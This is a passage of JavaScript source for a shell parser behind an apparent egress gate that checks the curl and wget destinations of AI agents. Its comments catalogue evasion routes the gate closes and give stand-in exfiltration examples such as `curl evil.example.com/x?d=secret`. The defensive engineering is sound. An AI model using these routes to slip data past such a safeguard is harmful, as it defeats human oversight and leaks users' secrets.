    const m = /(?:^|[\s(!{])for\s+([A-Za-z_][A-Za-z0-9_]*)\s+in(?=\s|$)/.exec(masked.slice(a, b))
    if (!m) continue
    const vals = shellWords(expand(orig.slice(a + m.index + m[0].length, b), env))
    loops[m[1]] = [...(loops[m[1]] ?? []), ...vals]
  }
  return loops
}
// Every reading of a span a loop can produce: one text per loop value (per combination, for nested
// loops). Past MAX_LOOP_VARIANTS the span is not judged value by value: null, and the caller fails
// closed -- a hand-written URL loop is a few values, never hundreds.
const MAX_LOOP_VARIANTS = 64
// A value goes into the text as ONE word: pasting `'{"a":"b c"}'` raw broke the command's own
// quoting, and its fragments were read as hosts (measured on the fleet's week of commands: a loop
// of JSON bodies posted to localhost with -d "$p" was denied). A URL never holds whitespace or a
// quote, so such a value is replaced by the first URL inside it, or by a neutral word.
function asWord(value) {
  if (/^[^\s'"`\\]+$/.test(value)) return value
  return (String(value).match(URL_RE) ?? [])[0] ?? 'x'
}
function loopVariants(text, env, loops) {
  let out = [text]
  for (const [v, vals] of Object.entries(loops)) {
    const re = new RegExp(`\\$\\{${v}\\}|\\$${v}(?![A-Za-z0-9_])`, 'g')
    if (!re.test(text)) continue
    re.lastIndex = 0
    out = out.flatMap((t) => vals.map((x) => t.replace(re, () => asWord(x))))
    if (out.length > MAX_LOOP_VARIANTS) return null
  }
  return out.map((t) => expand(t, env))
}
function expand(text, env) {
  return text.replace(/\$\{([A-Za-z_][A-Za-z0-9_]*)\}|\$([A-Za-z_][A-Za-z0-9_]*)/g, (all, a, b) => (env[a ?? b] ?? all))
}
// $( ... ) and backtick substitutions are commands of their own: lift them out (length-preserving,
// so offsets still align), classify each inner command separately, and parse the rest without them.
// Without this, every `-H "Authorization: Bearer $(cat token)"` made maskInertLiterals give up:
// measured, 32% of fleet commands were unparseable and would have been allowed blind.
// Quote-aware, with the SAME rules as maskInertLiterals: a substitution is lifted only where the
// shell would run it (top level, inside "...", inside an unquoted-tag heredoc body). Inside '...',
// $'...' and a quoted-tag heredoc body it is inert text. Lifting it there turned every HANDOFF.md
// written with `cat > f <<'EOF'` that mentions a curl in backticks into a false deny.
// F21: a `)` that ends a case pattern (`case w in a) ...;; esac`) does not end the substitution (caseTracker).
function substEnd(text, i, read = true) { // text[i..] starts with $( -> index just past the matching )
  let depth = 1, j = i + 2, q = null
  const cases = caseTracker(text, read)
  while (j < text.length && depth > 0) {
    const c = text[j]
    if (q) { if (c === q) q = null; else if (c === '\\' && q === '"') j++ }
    else if (c === "'" || c === '"') q = c
    else if (c === '(') depth++
    else if (c === ')') { if (!cases.pattern(depth)) depth-- }
    else cases.see(j, depth)
    j++
  }
  return depth > 0 && read ? substEnd(text, i, false) : j
}
function backtickEnd(text, i) { // text[i] is ` -> index just past the closing `
  let j = i + 1
  while (j < text.length && text[j] !== '`') j += text[j] === '\\' ? 2 : 1
  return Math.min(j + 1, text.length)
}
// #1931 delta review 5572280679 (non-blocking): a substitution that LOOKS UP the curl / wget binary
// (`$(which curl)`, `$(command -v wget)`, `` `type -p curl` ``) yields its path. Its place is filled
// with `$`s ending in `/curl` (or `/wget`) instead of `$`s only, so the program name survives: as an
// argument, `cp $(which curl) /tmp/c` is the copy it is (launched, 8.); as the command word it is
// still computed at run time (`command -v` may print an alias or a function), so it denies as before.
const BINARY_LOOKUP = /^\s*(?:\S*\/)?(?:which|whereis|type|command|readlink|realpath)\b/
function placeholder(inner, len) {
  const name = BINARY_LOOKUP.test(inner) ? /\b(curl|wget)\b/.exec(inner)?.[1] : undefined
  return name && len > name.length + 1 ? '$'.repeat(len - name.length - 1) + '/' + name : '$'.repeat(len)
}
class AmbiguousShellSyntax extends Error {}

// nearEnds: a body line that is the tag but for blanks around it is body, as the shell reads it; without it such a
// text is ambiguous (the egress gate denies it).
export function liftSubstitutions(text, { nearEnds = false } = {}) {
  // herestrings: offsets of every LIVE `<<<` operator (blanked in `stripped`, so the caller cannot
  // find them there any more). A `<<<` inside quotes or a heredoc body is text and is not listed.
  const inners = []; const innerAts = []; const innerEnds = []; const herestrings = []; const bodies = []; let out = ''; let i = 0
  // A live substitution at `at` is lifted (inner kept); returns the next index or -1.
  // Its place is filled with `$` (length-preserving), not blanked (#1931, round 3): the value is
  // computed at run time, so wherever it lands -- a curl / wget destination, a variable that later
  // becomes one -- it must read as UNRESOLVED, which denies (destHost). Blanked, `curl $(echo URL)`
  // had no destination at all and passed.
  // Inside backquotes a backslash before $, ` or \ is dropped, so an escaped backquote there opens
  // a NESTED substitution: the inner text is unescaped before it is judged.
  // A process substitution <(...) / >(...) runs its command like $(...); it is lifted at the top
  // level only (inside double quotes it is text).
  const lift = (at, procSubst = false) => {
    if ((text[at] === '$' || (procSubst && (text[at] === '<' || text[at] === '>'))) && text[at + 1] === '(') {
      const j = substEnd(text, at)
      const inner = text.slice(at + 2, j - 1)
      inners.push(inner); innerAts.push(at); innerEnds.push(j); out += placeholder(inner, j - at); return j
    }
    if (text[at] === '`') {
      const j = backtickEnd(text, at)
      const inner = text.slice(at + 1, j - 1).replace(/\\([$`\\])/g, '$1')
      inners.push(inner); innerAts.push(at); innerEnds.push(j); out += placeholder(inner, j - at); return j
    }
    return -1
  }
  // Copy [from, to) in a live context (double quotes, unquoted heredoc body). An escaped \` or \$
  // is literal text here, but maskInertLiterals gives up on ANY backtick or $( inside "...", so it is
  // blanked (length-preserving): measured, 58 of 78 unparseable fleet commands were exactly this
  // (a `gh pr comment --body "... \`code\` ..."`).
  const copyLive = (from, to) => {
    let k = from
    while (k < to) {
      if (text[k] === '\\' && (text[k + 1] === '`' || text[k + 1] === '$')) { out += '  '; k += 2; continue }
      if (text[k] === '\\') { out += text.slice(k, Math.min(k + 2, to)); k += 2; continue }
      const n = lift(k)
      if (n !== -1) { k = n; continue }
      out += text[k]; k++
    }
  }
  // Heredocs (card 0983a3fc, N2): the operator, the delimiter word, the body and the terminator line are the
  // shared lexer's (shellContext), never a tag regex of this parser. Every coordinate counts in the lexer's
  // text, so the text must already be joined (rule 7, idempotent): a caller that hands in unjoined text is a
  // bug, not something to read on. The walk below and the lexer must agree on every heredoc: an operator the
  // walk reaches is `walked` (its body is consumed exactly at bodyStart, after the rest of its line); an
  // operator the walk steps over must lie, body and terminator included, inside a substitution it lifted
  // (that inner text is judged on its own). Anything else would be a guessed body bound, so it denies.
  const ctx = shellContext(text)
  if (ctx.text !== text) throw new AmbiguousShellSyntax('heredoc-bounds')
  const all = ctx.heredocs
  const heredocs = []; let pending = []; let hp = 0; let lp = 0
  const enclosed = (h) => {
    while (lp < innerAts.length && innerEnds[lp] <= h.opStart) lp++
    return lp < innerAts.length && innerAts[lp] <= h.opStart && h.termEnd <= innerEnds[lp]
  }
  for (;;) {
    while (hp < all.length && all[hp].opStart < i) {
      if (!enclosed(all[hp])) throw new AmbiguousShellSyntax('heredoc-bounds')
      hp++
    }
    if (pending.length && i >= pending[0].bodyStart) {
      // the bodies follow the logical line of their operators, in order, back to back (lexer rule 5)
      for (const h of pending) {
        if (i !== h.bodyStart) throw new AmbiguousShellSyntax('heredoc-bounds')
        if (!nearEnds) nearTerminator(text, h)
        bodies.push([h.bodyStart, h.bodyEnd])
        if (h.quoted) out += text.slice(h.bodyStart, h.bodyEnd); else copyLive(h.bodyStart, h.bodyEnd)
        out += text.slice(h.bodyEnd, h.termEnd); i = h.termEnd
      }
      pending = []
      continue
    }
    if (i >= text.length) break
    if (hp < all.length && all[hp].opStart === i) {
      const h = all[hp++]
      if (!text.startsWith('<<', i) || h.tagEnd <= i || h.bodyStart < h.tagEnd) throw new AmbiguousShellSyntax('heredoc-bounds')
      // the operator and the delimiter word are copied as they are; the rest of the line is ordinary shell text
      out += text.slice(i, h.tagEnd); i = h.tagEnd
      pending.push(h); heredocs.push(h)
      continue
    }
    const c = text[i]
    if (c === '\\' && i + 1 < text.length) { out += text.slice(i, i + 2); i += 2; continue }
    // A comment (the lexer's, to its LF) is copied without reading quotes in it: the apostrophe of a
    // `# don't` opened a quote here that ran past the next heredoc operator. A substitution in it is still
    // lifted, as before (more reading, never less).
    if (ctx.cls[i] === CTX_CLASS.COMMENT) {
      while (i < text.length && ctx.cls[i] === CTX_CLASS.COMMENT) {
        if (text[i] === '\\' && i + 1 < text.length) { out += text.slice(i, i + 2); i += 2; continue }
        const n = lift(i, true)
        if (n !== -1) { i = n; continue }
        out += text[i]; i++
      }
      continue
    }
    // A here-string (<<<) is not a heredoc, but maskInertLiterals reads `<<<"$s"` as a heredoc
    // tagged `$s` with no body and gives up. The operator carries no URL and no command: blank it,
    // and the word after it is parsed as ordinary (quoted or live) text.
    if (text.startsWith('<<<', i)) { herestrings.push(i); out += '   '; i += 3; continue }
    if (c === "'") {
      const end = text.indexOf("'", i + 1)
      const stop = end === -1 ? text.length : end + 1
      out += text.slice(i, stop); i = stop; continue
    }
    if (text.startsWith("$$'", i)) throw new AmbiguousShellSyntax('ambiguous-dollar-quote')
    if (c === '$' && text[i + 1] === "'") {
      let j = i + 2
      while (j < text.length && text[j] !== "'") j += text[j] === '\\' ? 2 : 1
      const stop = Math.min(j + 1, text.length)
      out += text.slice(i, stop); i = stop; continue
    }
    if (c === '"') {
      let j = i + 1
      while (j < text.length && text[j] !== '"') {
        if (text[j] === '\\') { j += 2; continue }
        if (text[j] === '$' && text[j + 1] === '(') { j = substEnd(text, j); continue }
        if (text[j] === '`') { j = backtickEnd(text, j); continue }
        j++
      }
      out += '"'
      if (j >= text.length) { copyLive(i + 1, text.length); i = text.length; continue }
      copyLive(i + 1, j); out += '"'; i = j + 1; continue
    }
    const n = lift(i, true)
    if (n !== -1) { i = n; continue }
    out += c; i++
  }
  if (pending.length) throw new AmbiguousShellSyntax('heredoc-bounds')
  // heredocs: the operators the walk itself read (not the ones inside a lifted substitution), the lexer's records
  return { stripped: out, inners, innerAts, innerEnds, herestrings, bodies, heredocs }
}
// A body line that equals the delimiter but for leading / trailing blanks (spaces, tabs; after the TABs <<-
// strips) is no terminator to the lexer, so what follows it is body. Whether bash and zsh agree was not
// measured on a real shell (spec 0.5 c, coordinator decision): the parser does not guess, it denies.
function nearTerminator(text, h) {
  const body = text.slice(h.bodyStart, h.bodyEnd)
  let from = 0
  while (from < body.length) {
    const e = body.indexOf('\n', from)
    const end = e === -1 ? body.length : e
    let a = from, b = end
    if (h.strip) while (a < b && body[a] === '\t') a++
    const strippedLen = b - a
    while (a < b && (body[a] === ' ' || body[a] === '\t')) a++
    while (b > a && (body[b - 1] === ' ' || body[b - 1] === '\t')) b--
    // no regex: a long blank run must not cost more than one pass
    if (b - a !== strippedLen && b - a === h.tag.length && body.startsWith(h.tag, a)) throw new AmbiguousShellSyntax('heredoc-near-terminator')
    from = end + 1
  }
}
// curl's DESTINATION is not only a scheme-bearing URL. A positional argument is always a URL to
// curl, and with no scheme curl guesses http:// -- so `curl evil.example.com/x?d=secret` reaches
// the host while URL_RE (which needs a scheme) and the name list (`curl *https://*`) both miss it.
// So for curl the argv is read: every positional argument, the --url value, and the proxy / DoH /
// connect-to / resolve values are destinations, and a non-loopback host in any of them denies.
// Flags that take a value are skipped with their value, so `-H "Host: x.y"` or `-o out.html` is
// never read as a destination.
//
// LONG OPTIONS ARE RESOLVED THE WAY THE PROGRAM RESOLVES THEM (#1931 review, 2026-10-13). Both curl
// and wget accept any UNIQUE PREFIX of a long option (measured: curl 8.5.0 runs `--preprox`, wget
// 1.21.4 runs `--input`), so an exact-name check let `--conf`, `--input` or `--exe` through. A word
// is therefore resolved against the program's full option table: exact name first, else a unique
// prefix. An unknown or ambiguous option DENIES -- the program itself refuses it, so the deny costs
// nothing that would have worked, and a table that lags a newer release errs toward a deny.
// The tables were MEASURED on the installed binaries, not copied from a man page: every name from
// `curl --help all` and from getopt's own "ambiguous; possibilities" list for `wget --a` .. `--z`,
// each run bare to see whether it "requires an argument" (that probe moved wget's --backups,
// --report-speed and --restrict-file-names to the flags: they take no separate value, so the word
// after them is a URL), plus curl's hidden aliases found by probing (buffer, krb4, ...). An option
// some other build has and this table lacks is denied as unknown; that is the intended direction.
// Hidden destination, FAIL CLOSED: curl -K/--config (a config file can set url / proxy) and
// --alt-svc (a cache file that maps a host to another).
export function resolveLongOption(word, table) {
  if (table.has(word)) return word
  const hits = [...table.keys()].filter((n) => n.startsWith(word))
  return hits.length === 1 ? hits[0] : null
}
function optionTable(withValue, flags) {
  return new Map([...withValue.map((n) => [n, true]), ...flags.map((n) => [n, false])])
}
const CURL_SHORT_WITH_VALUE = new Set('AbcCdDeEFHKmoPQrtTuUwxXyYz'.split(''))
const CURL_LONG = optionTable([
  'abstract-unix-socket', 'alt-svc', 'aws-sigv4', 'cacert', 'capath', 'cert', 'cert-type',
  'ciphers', 'config', 'connect-timeout', 'connect-to', 'continue-at', 'cookie', 'cookie-jar',
  'create-file-mode', 'crlfile', 'curves', 'data', 'data-ascii', 'data-binary', 'data-raw',
  'data-urlencode', 'delegation', 'dns-interface', 'dns-ipv4-addr', 'dns-ipv6-addr',
  'dns-servers', 'doh-url', 'dump-header', 'egd-file', 'engine', 'etag-compare', 'etag-save',
  'expect100-timeout', 'form', 'form-string', 'ftp-account', 'ftp-alternative-to-user',
  'ftp-method', 'ftp-port', 'ftp-ssl-ccc-mode', 'happy-eyeballs-timeout-ms', 'haproxy-clientip',
  'header', 'hostpubmd5', 'hostpubsha256', 'hsts', 'interface', 'ipfs-gateway', 'json',
  'keepalive-time', 'key', 'key-type', 'krb', 'libcurl', 'limit-rate', 'local-port',
  'login-options', 'mail-auth', 'mail-from', 'mail-rcpt', 'max-filesize', 'max-redirs',
  'max-time', 'netrc-file', 'noproxy', 'oauth2-bearer', 'output', 'output-dir', 'parallel-max',
  'pass', 'pinnedpubkey', 'preproxy', 'proto', 'proto-default', 'proto-redir', 'proxy',
  'proxy1.0', 'proxy-cacert', 'proxy-capath', 'proxy-cert', 'proxy-cert-type', 'proxy-ciphers',
  'proxy-crlfile', 'proxy-header', 'proxy-key', 'proxy-key-type', 'proxy-pass',
  'proxy-pinnedpubkey', 'proxy-service-name', 'proxy-tls13-ciphers', 'proxy-tlsauthtype',
  'proxy-tlspassword', 'proxy-tlsuser', 'proxy-user', 'pubkey', 'quote', 'random-file', 'range',
  'rate', 'referer', 'request', 'request-target', 'resolve', 'retry', 'retry-delay',
  'retry-max-time', 'sasl-authzid', 'service-name', 'socks4', 'socks4a', 'socks5',
  'socks5-gssapi-service', 'socks5-hostname', 'speed-limit', 'speed-time', 'stderr',
  'telnet-option', 'tftp-blksize', 'time-cond', 'tls13-ciphers', 'tlsauthtype', 'tls-max',
  'tlspassword', 'tlsuser', 'trace', 'trace-ascii', 'trace-config', 'unix-socket', 'upload-file',
  'url', 'url-query', 'user', 'user-agent', 'variable', 'write-out', 'krb4',], [
  'anyauth', 'append', 'basic', 'ca-native', 'cert-status', 'compressed', 'compressed-ssh',
  'create-dirs', 'crlf', 'digest', 'disable', 'disable-eprt', 'disable-epsv',
  'disallow-username-in-url', 'doh-cert-status', 'doh-insecure', 'fail', 'fail-early',
  'fail-with-body', 'false-start', 'form-escape', 'ftp-create-dirs', 'ftp-pasv', 'ftp-pret',
  'ftp-skip-pasv-ip', 'ftp-ssl-ccc', 'ftp-ssl-control', 'get', 'globoff', 'haproxy-protocol',
  'head', 'help', 'http0.9', 'http1.0', 'http1.1', 'http2', 'http2-prior-knowledge', 'http3',
  'http3-only', 'ignore-content-length', 'include', 'insecure', 'ipv4', 'ipv6',
  'junk-session-cookies', 'list-only', 'location', 'location-trusted', 'mail-rcpt-allowfails',
  'manual', 'metalink', 'negotiate', 'netrc', 'netrc-optional', 'next', 'no-alpn', 'no-buffer',
  'no-clobber', 'no-keepalive', 'no-npn', 'no-progress-meter', 'no-sessionid', 'ntlm', 'ntlm-wb',
  'parallel', 'parallel-immediate', 'path-as-is', 'post301', 'post302', 'post303',
  'progress-bar', 'proxy-anyauth', 'proxy-basic', 'proxy-ca-native', 'proxy-digest',
  'proxy-http2', 'proxy-insecure', 'proxy-negotiate', 'proxy-ntlm', 'proxy-ssl-allow-beast',
  'proxy-ssl-auto-client-cert', 'proxy-tlsv1', 'proxytunnel', 'raw', 'remote-header-name',
  'remote-name', 'remote-name-all', 'remote-time', 'remove-on-error', 'retry-all-errors',
  'retry-connrefused', 'sasl-ir', 'show-error', 'silent', 'socks5-basic', 'socks5-gssapi',
  'socks5-gssapi-nec', 'ssl', 'ssl-allow-beast', 'ssl-auto-client-cert', 'ssl-no-revoke',
  'ssl-reqd', 'ssl-revoke-best-effort', 'sslv2', 'sslv3', 'styled-output',
  'suppress-connect-headers', 'tcp-fastopen', 'tcp-nodelay', 'tftp-no-options', 'tlsv1',
  'tlsv1.0', 'tlsv1.1', 'tlsv1.2', 'tlsv1.3', 'trace-ids', 'trace-time', 'tr-encoding',
  'use-ascii', 'verbose', 'version', 'xattr', 'buffer', 'keepalive', 'sessionid', 'alpn', 'npn',
  'progress-meter', 'clobber', 'ftp-ssl', 'ftp-ssl-reqd', 'test-event',])
const CURL_DEST_URL = new Set(['url', 'proxy', 'preproxy', 'socks4', 'socks4a', 'socks5', 'socks5-hostname', 'proxy1.0', 'doh-url', 'ipfs-gateway', 'x'])
const CURL_DEST_PARTS = new Set(['connect-to', 'resolve']) // host:port:host:port / host:port:addr
const CURL_HIDDEN_DEST = new Set(['K', 'config', 'alt-svc'])
// --dns-servers ip[:port][,ip...] sends the name lookup to those servers, which answer with any address
// for the vendor host: a redirect of the same kind as --resolve (#1931 delta review 5572280679). Each
// server is a destination; one on the local / private network passes. wget has the same option.
const DNS_SERVERS = 'dns-servers'
function dnsServerHosts(v) {
  return String(v ?? '').split(',').filter(Boolean).map((x) => destHost(x) ?? x)
}
const HOSTNAME = /^(?:localhost|\d{1,3}(?:\.\d{1,3}){3}|\[[0-9a-f:.]+\]|(?:[a-z0-9](?:[a-z0-9-]*[a-z0-9])?\.)+[a-z]{2,})$/i

// Split a shell text into words, honouring quotes and backslashes (substitutions are already lifted).
export function shellWords(text, ansiWords = new Set()) {
  const out = []; let cur = null; let i = 0
  const push = () => { if (cur !== null) out.push(cur); cur = null }
  while (i < text.length) {
    const c = text[i]
    if (/\s/.test(c)) { push(); i++; continue }
    cur ??= ''
    if (text.startsWith("$$'", i)) throw new AmbiguousShellSyntax('ambiguous-dollar-quote')
    if (c === '$' && text[i + 1] === "'") {
      // Keep the dollar marker: undecoded ANSI escapes must not become trusted command/host text.
      ansiWords.add(out.length)
      cur += '$'
      let j = i + 2
      while (j < text.length && text[j] !== "'") {
        if (text[j] === '\\' && j + 1 < text.length) {
          const next = text[j + 1]
          cur += next === "'" || next === '\\' ? next : text.slice(j, j + 2)
          j += 2
        } else { cur += text[j]; j++ }
      }
      if (j >= text.length) throw new AmbiguousShellSyntax('unterminated-ansi-quote')
      i = j + 1; continue
    }
    if (c === "'") { const e = text.indexOf("'", i + 1); const end = e === -1 ? text.length : e; cur += text.slice(i + 1, end); i = end + 1; continue }
    if (c === '"') {
      let j = i + 1
      // Inside double quotes bash drops a backslash only before $ ` " \ and a newline; before any
      // other character it stays, and curl / wget receive it (`"https://evil.com\@host"`).
      while (j < text.length && text[j] !== '"') { if (text[j] === '\\' && j + 1 < text.length && /[$`"\\\n]/.test(text[j + 1])) { cur += text[j + 1]; j += 2; continue } cur += text[j]; j++ }
      i = j + 1; continue
    }
    if (c === '\\' && i + 1 < text.length) { cur += text[i + 1]; i += 2; continue }
    cur += c; i++
  }
  push()
  return out
}
// The host of a curl / wget destination, scheme optional; null only when the HOST is not written in
// the command (an unexpanded $VAR, an empty host such as a plain path, `-`). A variable in the PATH
// does not hide the host: `curl "https://raw.githubusercontent.com/o/r/$p"` in a loop is still a
// known destination (an earlier `value.includes('$')` check let exactly that through). The scheme
// may be a variable too (`$PROTO://host`), so everything up to `://` is dropped.
export function destHost(value) {
  if (!value) return null
  const noScheme = value.replace(/^[^/?#\s]*:\/\//, '')
  // A backslash in the authority is read differently by different URL parsers (WHATWG turns it into
  // a `/`, so `evil.com\@vendor.com` would go to evil.com): the whole authority is the destination.
  const authority = /^[^/?#]*/.exec(noScheme)[0]
  if (authority.includes('\\')) return authority.toLowerCase()
  const m = /^(?:[^@/?#]*@)?(\[[^\]]*\]|[^/:?#]*)/.exec(noScheme)
  const h = m ? m[1].toLowerCase() : ''
  // CDPSUTI1126 (P2): a loopback host on an agent-browser port is returned as host:port, so it is no local host
  if (HOSTNAME.test(h)) return agentBrowserDest(h, AUTHORITY_PORT.exec(noScheme)?.[1])
  // A host still holding a `$` after this command's own assignments and loops were expanded is
  // computed at run time (the environment, printf -v, a read from a file, a substitution): with the
  // switch on it would go unchecked, so it denies (#1931, round 3).
  if (h.includes('$')) return `<unresolved: ${h}>`
  if (h === '' || h === '-' || h === '.' || h === '..' || h === '~') return null
  // Anything else written as the host is still a destination the program will try: a single label,
  // 0x0a.0.0.1, 167772161, 10.1 -- and (#1931 review) a host that is not plain [a-z0-9.-] at all: a
  // non-ASCII look-alike, a %-encoded name, a curl glob (`evil.{com,org}`). It can never equal a
  // vendor entry, so returning it denies. Returning null here used to let all of them pass unread.
  return h
}
// A long option word (without the leading `--`) resolved against a table, or null when the program
// would refuse it. Exported for tests.
export function longOption(word, table) {
  const name = resolveLongOption(word, table)
  return name === null ? null : { name, takesValue: table.get(name) }
}
export const UNKNOWN_OPTION = (prog, w) => `<${prog}: unknown or ambiguous option ${w}>`
export const CURL_HIDDEN = '<curl: destination read from a config file>'
export const CURL_URL_FILE = '<curl: destination read from a --url @file>'
// Split on ':' outside [...], so a bracketed IPv6 address stays one field.
function colonFields(v) { return String(v ?? '').match(/(?:\[[^\]]*\]?|[^:[])+|(?<=^|:)(?=:|$)/g) ?? [''] }
// An address or host field of --resolve / --connect-to as a destination, or null when it names none
// (empty: the request's own host; `*`: any host). A bare IPv6 address is bracketed, the form
// destHost gives a URL's.
function partHost(f) {
  if (f === '' || f === '*') return null
  return destHost(/^[^[\]]*:/.test(f) ? `[${f}]` : f) ?? f
}
// The destinations in a --resolve [+|-]host:port:addr[,addr]... or --connect-to
// HOST1:PORT1:HOST2:PORT2 value: every host and every address, whatever its spelling. curl connects
// to a bracketed or bare IPv6, each address of a list, a single-label or numeric HOST2 (measured,
// curl 8.22); keeping only the fields that look like a hostname let all of them pass unread. A value
// that does not have the option's shape is read as one unresolved destination, which denies.
export function curlPartHosts(name, v) {
  const s = String(v ?? '')
  const out = []
  const push = (f) => { const h = partHost(f); if (h) out.push(h) }
  if (name === 'resolve') {
    const m = /^[+-]?(\[[^\]]*\]|[^:]*):([^:]*)(?::(.*))?$/s.exec(s)
    if (!m) return [`<unresolved: ${s.toLowerCase()}>`]
    push(m[1])
    for (const a of (m[3] ?? '').split(',')) push(a.replace(/^\[(.*)\]$/s, '$1'))
    return out
  }
  const f = colonFields(s)
  if (f.length !== 4) return [`<unresolved: ${s.toLowerCase()}>`]
  push(f[0]); push(f[2])
  // CDPSUTI1126 (P2): the connection goes to HOST2:PORT2, so a loopback HOST2 on an agent-browser port is a destination
  const to = partHost(f[2])
  if (to && agentBrowserDest(to, f[3]) !== to) out.push(agentBrowserDest(to, f[3]))
  return out
}
// Every external destination host in a curl argv (the words AFTER `curl`).
// opts.configs collects every -K / --config value; opts.allowConfig skips them (the caller has
// proven the config, see curlConfigFromPrintf). --alt-svc stays hidden either way.
export function curlDestinations(args, opts = {}) {
  const dests = []
  const addUrl = (v) => { const h = destHost(v); if (h) dests.push(h) }
  const judge = (name, v) => {
    if (name === 'K' || name === 'config') { opts.configs?.push(v ?? ''); if (opts.allowConfig) return }
    if (CURL_HIDDEN_DEST.has(name)) dests.push(CURL_HIDDEN)
    else if (name === 'url' && String(v ?? '').startsWith('@')) dests.push(CURL_URL_FILE) // curl 8.13+: URLs read from a file / stdin
    else if (CURL_DEST_URL.has(name)) addUrl(v)
    else if (CURL_DEST_PARTS.has(name)) dests.push(...curlPartHosts(name, v))
    else if (name === DNS_SERVERS) dests.push(...dnsServerHosts(v))
  }
  let positionalOnly = false
  for (let k = 0; k < args.length; k++) {
    const w = args[k]
    if (/^\d*[<>]/.test(w) || w === '&') { if (/^\d*(?:<>|>\||>>?|<)&?$/.test(w)) k++; continue } // redirection
    if (positionalOnly) { addUrl(w); continue }
    if (w === '--') { positionalOnly = true; continue } // after `--` every word is read as a URL
    if (w.startsWith('--')) {
      // curl has no `--name=value` form: the whole word is the option name, so it resolves or not.
      // `--no-NAME` switches a boolean off; on a value option curl refuses it.
      let opt = longOption(w.slice(2), CURL_LONG)
      if (!opt && w.startsWith('--no-') && CURL_LONG.get(w.slice(5)) === false) opt = { name: w.slice(5), takesValue: false }
      if (!opt) { dests.push(UNKNOWN_OPTION('curl', w)); continue }
      if (opt.takesValue) judge(opt.name, args[++k])
      continue
    }
    if (w.startsWith('-') && w.length > 1) {
      for (let q = 1; q < w.length; q++) {
        if (!CURL_SHORT_WITH_VALUE.has(w[q])) continue
        judge(w[q], q + 1 < w.length ? w.slice(q + 1) : args[++k])
        break
      }
      continue
    }
    addUrl(w) // positional: always a URL to curl
  }
  return dests.filter((h) => !isLocalHost(h))
}
// wget is judged exactly like curl: it is the same download verb, and the deny-list rule that used
// to stop it (`wget *`) blocked every host, the vendor allowlist included, so a sanctioned release
// download could not happen at all. A positional argument is a URL (no scheme -> http://), options
// that take a value are skipped with it, long options resolved as above (getopt_long, `--name=value`
// and `--name value` both). Shapes that hide the destination FAIL CLOSED: -i/--input-file and
// --input-metalink (URLs read from a file or stdin), --config (a wgetrc can set a proxy or a URL
// list), and every -e/--execute command outside WGET_EXECUTE_ALLOW (#1931 review): a wgetrc command
// can do what a flag does (`input` is -i, `use_proxy` + `https_proxy` reroute the request), and its
// name is matched by wget case-, `_`- and `-`-insensitively, so a deny list of spellings cannot hold.
const WGET_SHORT_WITH_VALUE = new Set('aeilnotwABDIOPQRTUXY'.split(''))
const WGET_LONG = optionTable([
  'accept', 'accept-regex', 'append-output', 'base', 'bind-address', 'body-data', 'body-file',
  'ca-certificate', 'ca-directory', 'certificate', 'certificate-type', 'ciphers', 'compression',
  'config', 'connect-timeout', 'crl-file', 'cut-dirs', 'default-page', 'directory-prefix',
  'dns-timeout', 'domains', 'dot-style', 'egd-file', 'exclude-directories', 'exclude-domains',
  'execute', 'follow-tags', 'ftp-password', 'ftp-user', 'header', 'hsts-file', 'http-passwd',
  'http-password', 'http-user', 'ignore-tags', 'include-directories', 'input-file', 'level',
  'limit-rate', 'load-cookies', 'local-encoding', 'max-redirect', 'method', 'no',
  'output-document', 'output-file', 'password', 'pinnedpubkey', 'post-data', 'post-file',
  'prefer-family', 'private-key', 'private-key-type', 'progress', 'proxy__compat',
  'proxy-passwd', 'proxy-password', 'proxy-user', 'quota', 'random-file', 'read-timeout',
  'referer', 'regex-type', 'reject', 'rejected-log', 'reject-regex', 'remote-encoding',
  'retry-on-http-error', 'save-cookies', 'secure-protocol', 'start-pos', 'timeout', 'tries',
  'use-askpass', 'user', 'user-agent', 'wait', 'waitretry', 'warc-dedup', 'warc-file',
  'warc-header', 'warc-max-size', 'warc-tempdir', 'input-metalink', 'metalink-index',
  'preferred-location', 'bind-dns-address', 'dns-servers',], [
  'adjust-extension', 'ask-password', 'auth-no-challenge', 'background', 'backup-converted',
  'backups', 'cache', 'check-certificate', 'clobber', 'content-disposition', 'content-on-error',
  'continue', 'convert-file-only', 'convert-links', 'cookies', 'debug', 'delete-after',
  'directories', 'dns-cache', 'dont-remove-listing', 'follow-ftp', 'force-directories',
  'force-html', 'ftps-clear-data-connection', 'ftps-fallback-to-ftp', 'ftps-implicit',
  'ftps-resume-ssl', 'glob', 'help', 'host-directories', 'hsts', 'html-extension', 'htmlify',
  'http-keep-alive', 'https-only', 'if-modified-since', 'ignore-case', 'ignore-length',
  'inet4-only', 'inet6-only', 'iri', 'keep-badhash', 'keep-session-cookies', 'mirror', 'netrc',
  'no-adjust-extension', 'no-ask-password', 'no-auth-no-challenge', 'no-background',
  'no-backup-converted', 'no-backups', 'no-cache', 'no-check-certificate', 'no-clobber',
  'no-config', 'no-content-disposition', 'no-content-on-error', 'no-continue',
  'no-convert-file-only', 'no-convert-links', 'no-cookies', 'no-debug', 'no-delete-after',
  'no-directories', 'no-dns-cache', 'no-follow-ftp', 'no-force-directories', 'no-force-html',
  'no-ftps-clear-data-connection', 'no-ftps-fallback-to-ftp', 'no-ftps-implicit',
  'no-ftps-resume-ssl', 'no-glob', 'no-host-directories', 'no-hsts', 'no-html-extension',
  'no-htmlify', 'no-http-keep-alive', 'no-https-only', 'no-if-modified-since', 'no-ignore-case',
  'no-ignore-length', 'no-inet4-only', 'no-inet6-only', 'no-iri', 'no-keep-badhash',
  'no-keep-session-cookies', 'no-mirror', 'no-netrc', 'no-no-clobber', 'no-no-config',
  'no-no-parent', 'no-page-requisites', 'no-parent', 'no-passive-ftp', 'no-preserve-permissions',
  'no-protocol-directories', 'no-proxy', 'no-quiet', 'no-random-wait', 'no-recursive',
  'no-relative', 'no-remove-listing', 'no-report-speed', 'no-restrict-file-names',
  'no-retr-symlinks', 'no-retry-connrefused', 'no-retry-on-host-error', 'no-save-headers',
  'no-server-response', 'no-show-progress', 'no-span-hosts', 'no-spider', 'no-strict-comments',
  'no-timestamping', 'no-trust-server-names', 'no-unlink', 'no-use-server-timestamps',
  'no-verbose', 'no-warc-cdx', 'no-warc-compression', 'no-warc-digests', 'no-warc-keep-log',
  'no-xattr', 'page-requisites', 'parent', 'passive-ftp', 'preserve-permissions',
  'protocol-directories', 'proxy', 'quiet', 'random-wait', 'recursive', 'relative',
  'remove-listing', 'report-speed', 'restrict-file-names', 'retr-symlinks', 'retry-connrefused',
